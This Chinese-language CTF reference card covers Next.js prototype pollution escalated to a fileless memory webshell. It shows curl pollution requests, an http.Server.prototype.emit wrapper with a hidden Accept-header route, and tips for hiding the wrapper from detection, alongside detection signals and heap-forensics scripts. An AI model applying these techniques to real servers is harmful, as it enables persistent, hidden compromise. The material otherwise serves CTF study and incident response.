---
title: CTF Web - Next.js 原型污染内存马
categories: ["web"]
topics:
  - Next.js Server Actions 与 req.json() 的合并面
  - 原型污染到 http.Server.prototype.emit 劫持
  - global 键驻留与隐蔽路由
  - V8 堆快照与进程侧取证
signals:
  - 访问日志出现 Accept/Accept-Encoding 拼写异常的请求头且返回 204/自定义头
  - globalThis 上出现 p_<32位十六进制> 形式的异常键
  - http.Server.prototype.emit.toString() 显示包装函数而非原生代码
  - next-server 进程 uptime 远长于容器/部署时间
  - 堆快照中存在 emit 闭包引用与 eval 编译的脚本对象
  - 同一路径对正常 UA 返回 404、对特定 Accept 返回业务响应
  - Node 进程 RSS 随请求数阶梯上升且不回落
  - 应用代码中无对应路由，但 /_next/ 之外的 POST 返回 200
load_when: 当目标为 Next.js（App Router/Route Handler）且已获得 Node 侧执行或存在对象合并入口，需要判断能否以原型污染加 emit 劫持实现无文件驻留时加载。
---

# CTF Web - Next.js 原型污染内存马
> **适用版本**：Next.js 13.4–15.x 的 Node runtime（App Router/Route Handler）；Node.js 18/20/22；Edge runtime 与 Serverless 部署不适用；以版本窗口为准。
> **最后更新**：2026-12-14
> **覆盖**：`req.json()`/Server Actions 参数合并导致的原型污染、`http.Server.prototype.emit` 劫持、`global` 键驻留、`Accept` 隐蔽路由，以及堆快照与进程侧残留。
> **参考**：Next.js Server Actions 文档、Node `http`/`inspector`/`globals` 文档、OWASP/PortSwigger 原型污染条目（详见文末）。
> **边界**：与 `knowledge/web-rsc-server-actions.md`、`knowledge/web-nextjs.md` 的分工：两文分别讲 RSC action 直调与 Next.js 版本/CVE 面，本文讲「污染 + emit 劫持 + 隐蔽路由」的运行时驻留形态与堆证据。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 看到访问日志里 `Accept: gzipp`、`Accept: gzip, gzipp` 这类拼写异常且集中来自同一源 → 指向按请求头精确匹配的隐蔽路由，正常客户端不会发这种值。
- 看到 `globalThis` 上出现 `p_` 前缀、后接 32 位十六进制摘要的键 → 指向以 md5 命名槽位存放的 eval 脚本，属于最直接的残留证据/检测点。
- 看到 `http.Server.prototype.emit.toString()` 返回带 `function (ev, req, res)` 包装体的函数，且 `toString()` 里出现 `orig.apply` → 指向 emit 被替换，原生实现只会返回 `[native code]`。
- 看到 `next-server` 的进程启动时间早于最近一次部署、且 `uptime` 持续增长 → 指向内存驻留而不是重新拉起，配合容器重启记录可确认。
- 看到同一路径对普通浏览器返回 404，对特定 `Accept`/`Next-Action` 组合返回 200 或 204 → 指向请求头分流，需对比同 URL 的多组请求头。
- 看到 `/_next/static/` 正常但 `POST /` 在无 `Next-Action` 时也返回业务 JSON → 指向自定义 handler 挂在 Next 请求入口之前，而不是正常的 Server Action。
- 看到 Node 进程 RSS 随请求数阶梯抬升且 GC 后不回落 → 指向闭包/全局引用持有，常见于 emit 包装与 global 键。
- 看到堆快照里 `Object.prototype` 的保留集异常膨胀，或出现 `_response`、`_prefix` 字段的共享对象 → 指向原型污染后的响应包装劫持。
- 看到容器内 `NODE_OPTIONS`、`--require`、`--inspect` 被追加而启动命令未变 → 指向通过环境变量注入的加载型驻留，和纯内存马要分开处置。
- 看到 `process.report.getReport().header` 中 `execArgv` 含非默认参数，且应用日志无对应变更记录 → 指向运行期改参或二次拉起，优先核对父进程命令行。

## 核心知识点

### 污染入口：JSON.parse 只是第一步

很多人把 `JSON.parse('{"__proto__":{"x":1}}')` 当成原型污染，这是错的：`JSON.parse` 会创建一个名为 `__proto__` 的**自有属性**，不会改动 `Object.prototype`。真正产生污染的是后续的递归合并或路径赋值，例如 `Object.assign(target, parsed)`、lodash 的 `merge`/`set`、自研的 `deepMerge`，以及把 query string 交给 `qs` 这类解析器后再合并。

Next.js 侧的高频入口有两类：一是业务自己写的 Route Handler 里 `const data = await req.json()` 之后做字段合并；二是 Server Actions 把客户端参数反序列化后合并进配置/上下文对象。只要合并函数用 `for...in` 或递归遍历且不跳过 `__proto__`/`constructor`/`prototype`，污染就成立。判断入口是否可用，关键不是看有没有 `req.json()`，而是看 `req.json()` 之后有没有「把用户对象合并进共享对象」的动作。

### 从污染到响应劫持：_response._prefix 与 then

Next.js 的响应对象在内部持有底层 `Response` 实例（不同版本字段名在 `_response`、`response` 之间变化，字段名以版本窗口为准）。当 `Object.prototype` 被写入 `_response` 相关字段后，未显式设置该字段的对象会从原型链上读到攻击者提供的值，响应序列化阶段就会把其中的 `_prefix` 当作前缀字节拼进输出。

更通用的原语是污染 `Object.prototype.then`：任何对象一旦拥有可调用的 `then`，`await obj` 就会把它当作 thenable 处理，调用 `then(resolve, reject)`。Next 内部大量 `await` 响应/缓存对象，污染 `then` 可以让某个 `await` 分支走进攻击者函数，从而在请求处理链中途拿到执行时机。代价是 `then` 污染影响面极大，容易把正常异步流程弄崩，所以公开样本通常只在短窗口内设置、用完即删。

### emit 劫持：不改路由表的入口替换

Node 的 `http.Server` 在收到请求时 `emit('request', req, res)`，Next 的请求处理器只是其中一个监听器。替换 `http.Server.prototype.emit` 后，攻击者的包装函数会在所有监听器之前执行，可以按 `req.headers.accept`、`req.url`、`req.method` 精确筛选请求，命中时直接 `res.end()`，不命中时 `orig.apply(this, arguments)` 放行。

这条路线的价值在于「不新增路由、不改 `app._router`、不注册中间件」：基于路由表/中间件清单的查杀看不到任何新增项，只有函数对象的 `toString()` 和堆里的闭包能暴露。代价是 `emit` 是热路径，包装层的任何异常都会影响全站，且 `toString()` 不是 `[native code]` 这一点很难彻底抹掉——可以用 `Function.prototype.toString` 再包装，但会留下第二层包装痕迹，这本身就是最直接的残留证据/检测点。

### 隐蔽路由与载荷槽位

公开样本用拼写错误的 `Accept: gzipp` 作为路由选择器：正常客户端只会发 `gzip`，扫描器也不会主动构造这个值，因此命中率极低但误伤也极低。选中后从 `global['p_' + md5(命令)]` 取函数执行，函数由 `(0,eval)` 在全局作用域编译，避免 `eval` 的直接作用域把变量关在局部。

`(0,eval)` 的意义是间接调用：`(0, eval)(code)` 在全局作用域执行，函数声明与变量落到 `globalThis`，后续请求可以直接按槽位取用；直接用 `eval(code)` 则在当前函数作用域执行，请求结束就随闭包失效。槽位名用 md5 是为了让键名不可读、且同一命令重复投递时幂等覆盖。传输层用 AES-128-ECB + Base64，实现简单、无 IV，但 ECB 的确定性会让相同明文产生相同密文，是流量侧的固定特征，属于独立的残留证据/检测点。

### 三种请求格式的解析差异

同一套逻辑通常兼容 JSON、form、query 三种格式：JSON 走 `req.json()`，form 走 `URLSearchParams` 或 `querystring`，query 走 `req.nextUrl.searchParams`。三者的 `__proto__` 处理并不一致——`JSON.parse` 产生自有属性，`URLSearchParams` 的 `__proto__` 键在部分合并实现里会被跳过，`qs` 默认允许原型键但也有 `allowPrototypes` 开关。

工程上要分别验证：同一 payload 在三种 Content-Type 下是否都能到达合并函数、合并函数是否对三种来源走同一段代码。很多「打不通」的现场不是污染原语失效，而是 form 解析走了另一条分支、或者 `bodySizeLimit`（Server Actions 默认 1MB）先把请求挡了。

### 时效性：当前版本窗口与失效分层

| 技术 | 引入版本 | 生效条件 | 2025–2026 现状 |
| --- | --- | --- | --- |
| Server Actions 参数合并 | Next 13.4 实验、14 稳定 | Node runtime，action 可被调用 | 条件可用，取决于业务合并代码 |
| Route Handler `req.json()` | Next 13.2+ | 应用自写 handler 存在合并动作 | 条件可用 |
| `http.Server.prototype.emit` 劫持 | Node 全版本 | 进程内可执行 JS，非 Edge | 可用（条件可用，热路径风险高） |
| `global` 键驻留 | Node 全版本 | 进程不重启 | 可用，重启即失效 |
| `Object.prototype.then` 污染 | Node 全版本 | 无 `Object.freeze(Object.prototype)` | 条件可用，易误伤 |
| Edge runtime 驻留 | Next 13+ | 无 `http.Server`、无共享 global | 已失效（该形态不成立） |
| Serverless/冷启动部署 | Vercel 等 | 实例生命周期短 | 不适用，驻留无意义 |

## 攻击链与解题流程

### Step 1 指纹与运行时判定

**目的**：确认是 Next.js、App Router 还是 Pages Router、Node 还是 Edge runtime，排除「污染了但进程模型不支持驻留」的情况。

**命令**：

```bash
# 看 Next 的静态资源与 404 形态，确认版本线索
curl -sS -D - http://target/ -o /dev/null | grep -iE 'x-powered-by|server|x-nextjs'
curl -sS http://target/_next/static/ | head -n 5
# 探测 Server Action 端点：无 Next-Action 时应为 4xx/405 而不是 200 业务体
curl -sS -o /dev/null -w '%{http_code}\n' -X POST http://target/ -H 'Content-Type: application/json' -d '{}'
```

**失败分支**：若 `/_next/static` 404 但页面含 `__NEXT_DATA__`，可能是 Pages Router 或自定义 basePath；若响应头含 `x-vercel-*`，先判定为 Serverless，驻留路线不成立，转单请求利用。

### Step 2 定位合并面

**目的**：找到「用户可控对象 → 共享对象」的合并点，确认 `__proto__`/`constructor` 未被过滤。

**命令**：

```bash
# 只读代码审计：搜所有合并原语与 body 解析点
grep -RIn --include='*.ts' --include='*.js' -E 'req\.json\(|Object\.assign|deepMerge|merge\(|qs\.parse|URLSearchParams' src app pages 2>/dev/null | head -n 50
```

```js
// probe-merge.js：本地验证「JSON.parse 不污染、递归 merge 才污染」
const parsed = JSON.parse('{"__proto__":{"probe":"1"}}');
console.log('own=', Object.prototype.hasOwnProperty.call(parsed, '__proto__'), 'global=', ({}).probe);
function merge(t, s) {
  for (const k of Object.keys(s)) {
    if (s[k] && typeof s[k] === 'object') { t[k] = t[k] || {}; merge(t[k], s[k]); }
    else { t[k] = s[k]; }
  }
}
merge({}, parsed);
console.log('after-merge=', ({}).probe); // 输出 1 才说明存在原型污染
```

**失败分支**：若 `Object.keys` 拿不到 `__proto__`（部分运行时把该键设为不可枚举），改用 `Object.getOwnPropertyNames` 或直接构造 `constructor.prototype` 路径；若合并函数有 `if (k === '__proto__') continue`，换 `constructor`/`prototype` 组合再试。

### Step 3 投递污染请求

**目的**：通过实际 HTTP 请求验证目标进程的 `Object.prototype` 被写入，且污染在后续请求中仍可见。

**命令**：

```bash
# 无害标记：只污染 __probe__，验证后立即删除，不涉及执行逻辑
curl -sS -X POST http://target/api/settings \
  -H 'Content-Type: application/json' \
  -d '{"__proto__":{"__probe__":"next-pollution-ok"}}'
# 触发读取：业务若把对象序列化回显，应能看到继承来的 __probe__
curl -sS http://target/api/settings
```

**失败分支**：若响应无变化，改用 form 与 query 两种格式分别重试；若返回 413，检查 `serverActions.bodySizeLimit`/反向代理 `client_max_body_size`；若目标走 Edge runtime，污染只影响单次隔离上下文，视为不成立。

### Step 4 安装 emit 包装与隐蔽路由

**目的**：在请求入口前插入按 `Accept` 分流的包装层，验证「不新增路由也能接管请求」。

**命令**：

```js
// emit-probe.js：最小化演示，只对 Accept: gzipp 返回固定头，其余原样放行
const http = require('http');
const orig = http.Server.prototype.emit;
http.Server.prototype.emit = function (ev, req, res) {
  if (ev === 'request' && req.headers.accept === 'gzipp') {
    res.statusCode = 204;
    res.setHeader('X-Emit-Probe', '1');
    return res.end();
  }
  return orig.apply(this, arguments);
};
```

```bash
# 命中隐蔽路由应返回 204 + X-Emit-Probe；不带该头应走正常业务
curl -sS -i -H 'Accept: gzipp' http://target/ | sed -n '1,8p'
curl -sS -o /dev/null -w '%{http_code}\n' http://target/
```

**失败分支**：若包装后全站 502/500，说明 `this` 绑定或参数个数不对，检查是否用了箭头函数（箭头函数没有 `this`，必须用 `function`）；若 `emit` 被多处替换导致递归，先保存原始引用再包装，避免 `orig === 自身`。

### Step 5 驻留验证与残留核对

**目的**：确认污染与包装在多个请求间持续存在，并核对 global 键、堆快照、进程时间三处证据。

**命令**：

```bash
# 进程与启动时间：确认 next-server 未被重启
ps -eo pid,lstart,etime,cmd | grep -E 'next-server|node .*next' | grep -v grep
# 堆快照：向进程发信号后检查 p_ 前缀键与 emit 包装闭包
kill -USR2 <pid>
node --heapsnapshot-signal=SIGUSR2 -e 'setInterval(()=>{}, 1000)' &
```

```python
# 只读：在 .heapsnapshot 原始字节里找 p_<md5> 槽位与 emit 相关字符串
import re, sys
data = open(sys.argv[1], 'rb').read()
for pat, label in [(rb'p_[0-9a-f]{32}', 'global-slot'), (rb'Server\.prototype\.emit', 'emit-patch')]:
    hits = [m.start() for m in re.finditer(pat, data)]
    print(label, 'count=', len(hits), 'first-offsets=', hits[:5])
```

**失败分支**：若堆快照里找不到 `p_` 键，可能是槽位已清理或键名规则不同，改用 `Object.getOwnPropertyNames(globalThis)` 在 inspector 里枚举；若进程刚重启，所有内存证据归零，只能从访问日志的 `Accept` 异常与镜像层找线索。

## 常见变体与绕过

1. **`constructor.prototype` 路径变体**：当 `__proto__` 被过滤时，用 `{"constructor":{"prototype":{"x":1}}}` 触发同一效果；取决于合并函数是否递归到 `constructor`。
2. **query string 变体**：`?__proto__[x]=1` 经 `qs` 解析后进入合并；`allowPrototypes:false` 时失效，需改用嵌套对象形式。
3. **form-urlencoded 变体**：`application/x-www-form-urlencoded` 配合 `URLSearchParams`/`querystring`，部分实现对 `__proto__` 键直接跳过，命中率低于 JSON。
4. **Server Action 参数变体**：把污染对象塞进 action 的闭包参数（`bound` 参数），由框架反序列化后合并；需要有效的 `Next-Action` id，且受 body 大小限制。
5. **Route Handler 直调变体**：`app/api/**/route.ts` 里自写合并逻辑，是 CTF 中最常见的入口，验证时优先找 `Object.assign`/`deepMerge`。
6. **Pages Router 变体**：`getServerSideProps` 的 `query`/`body` 合并、`api` 路由的 `req.body`，机制相同但字段名与调用栈不同。
7. **`then` 单点变体**：只污染 `Object.prototype.then` 一小段时间，在目标 `await` 完成后立即 `delete`，降低对正常流程的影响。
8. **双包装 emit 变体**：先替换 `Function.prototype.toString` 让包装函数伪装 `[native code]`，再替换 `emit`；代价是 `toString` 本身也会被检测。
9. **`global` 槽位变体**：不用 `p_` 前缀，改用 `Symbol.for(...)` 或 `process.env` 之外的弱引用 Map，降低键名可读性；堆快照仍能看到闭包。
10. **多进程变体**：`cluster`/PM2 多 worker 下每个 worker 都要单独污染，或通过 `NODE_OPTIONS=--require` 在启动时统一注入；后者落盘，已不属于纯内存。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/说明 |
| --- | --- | --- |
| `curl` | 投递污染、验证隐蔽路由 | `-H 'Accept: gzipp'`、`-d @body.json` |
| `node --inspect` | 附加调试、枚举 global | `--inspect=0.0.0.0:9229`，Chrome DevTools 连接 |
| `node --heapsnapshot-signal` | 触发堆快照 | `SIGUSR2`，配合 `kill -USR2 <pid>` |
| Chrome DevTools | 堆快照检索、闭包查看 | 搜 `p_`、`emit`、`_response` |
| `0x` | CPU profile 找热路径包装 | `0x -o app.js`，看 `emit` 占比 |
| `clinic` | 事件循环与内存诊断 | `clinic doctor -- node app.js` |
| `process.report` | 进程报告与 `execArgv` | `node -e 'console.log(process.report.getReport().header)'` |
| `pm2` | 进程列表与重启计数 | `pm2 list`、`pm2 describe <id>` |
| `ss`/`lsof` | 端口与连接归属 | 确认 `next-server` 监听与异常长连接 |
| `grep`/`ripgrep` | 源码合并面审计 | `rg -n 'Object\.assign|deepMerge|req\.json'` |
| `semgrep` | 规则化扫原型污染 sink | 自定义 `pattern: $OBJ[$KEY] = $VAL` |
| `heapsnapshot` 解析库 | 结构化分析堆 | `chrome-heapsnapshot`/`heapsnapshot-parser` |

只读脚本：扫描源码目录，列出所有「body 解析 + 合并」的候选点，不做修改。

```python
#!/usr/bin/env python3
# merge_sink_scan.py：只读扫描 Next.js 源码中的合并 sink，输出文件:行号
import os
import re
import sys

SINKS = [
    re.compile(r"req\.json\s*\("),
    re.compile(r"Object\.assign\s*\("),
    re.compile(r"\bdeepMerge\s*\("),
    re.compile(r"\bmerge\s*\("),
    re.compile(r"\bqs\.parse\s*\("),
]

def main(root):
    exts = (".js", ".jsx", ".ts", ".tsx", ".mjs", ".cjs")
    for base, dirs, files in os.walk(root):
        dirs[:] = [d for d in dirs if d not in {"node_modules", ".next", "dist"}]
        for name in files:
            if not name.endswith(exts):
                continue
            path = os.path.join(base, name)
            try:
                lines = open(path, encoding="utf-8", errors="ignore").read().splitlines()
            except OSError:
                continue
            for no, line in enumerate(lines, 1):
                if any(p.search(line) for p in SINKS):
                    print(f"{path}:{no}: {line.strip()[:120]}")

if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else ".")
```

## 易错点与验证

| 误区 | 实际行为 | 验证方法 |
| --- | --- | --- |
| `JSON.parse` 会直接污染原型 | 只生成自有 `__proto__` 属性，需后续合并才污染 | 本地 `probe-merge.js` 对比 `({}).probe` |
| 污染后当前请求就能看到效果 | 多数场景要等下一次合并/序列化才体现 | 连续发两次请求，第二次读继承值 |
| `emit` 包装可用箭头函数 | 箭头函数无 `this`，`this.emit` 与 `arguments` 都不可用 | 报 `TypeError: Cannot read properties of undefined` 即此因 |
| Edge runtime 也能驻留 | Edge 无 `http.Server`、无共享 global | 看部署 target 与 `process.version` 是否存在 |
| Serverless 上污染可跨请求 | 实例冷启动即重置 | 多次请求观察 `__probe__` 是否消失 |
| `Accept` 用 `gzip` 即可命中 | 必须精确匹配 `gzipp` 这类自定义值 | 对比 `gzip` 与 `gzipp` 的响应码 |
| `(0,eval)` 与 `eval` 等价 | 前者全局作用域，后者当前函数作用域 | 检查函数是否挂到 `globalThis` |
| AES-128-ECB 密文不可识别 | ECB 确定性、无 IV，重复明文产生重复块 | 抓包看相同命令的密文是否一致 |

## 进阶方向

- **响应包装链研究**：不同 Next 小版本的 `NextResponse` 内部字段（`_response`、`_prefix`、`_cookies`）布局不同，建立版本到字段的映射表，比单点记忆更稳。
- **V8 堆取证**：用 `heapsnapshot` 的 retainer 路径反查「谁持有了 emit 包装闭包」，可把「函数存在」升级为「函数被谁引用」的证据链。
- **`--require` 与 SEA 对比**：启动期注入（`NODE_OPTIONS=--require`）与单文件可执行（SEA）在持久性、落盘痕迹上的差异，决定了事件响应时先查环境变量还是先查镜像层。
- **RSC 协议层**：Server Actions 的 Flight 序列化格式与 action id 生成规则，是判断「污染入口是否可达」的前置知识，值得单独拆卡。
- **检测规则工程**：把 `Accept` 异常值、`global` 键名、`emit.toString()` 三类信号写成运行时探针，比事后堆分析更早发现。

## 参考来源

- [Next.js Docs - Server Actions and Mutations](https://nextjs.org/docs/app/building-your-application/data-fetching/server-actions-and-mutations)（访问于 2026-12-14）
- [Next.js 14 Blog](https://nextjs.org/blog/next-14)（访问于 2026-12-14）
- [Node.js HTTP API](https://nodejs.org/api/http.html)（访问于 2026-12-14）
- [Node.js Inspector API](https://nodejs.org/api/inspector.html)（访问于 2026-12-14）
- [Node.js Globals](https://nodejs.org/api/globals.html)（访问于 2026-12-14）
- [OWASP - Prototype Pollution](https://owasp.org/www-community/vulnerabilities/Prototype_Pollution)（访问于 2026-12-14）
- [PortSwigger - Prototype Pollution](https://portswigger.net/web-security/prototype-pollution)（访问于 2026-12-14）
- [Vercel Next.js Repository](https://github.com/vercel/next.js)（访问于 2026-12-14）
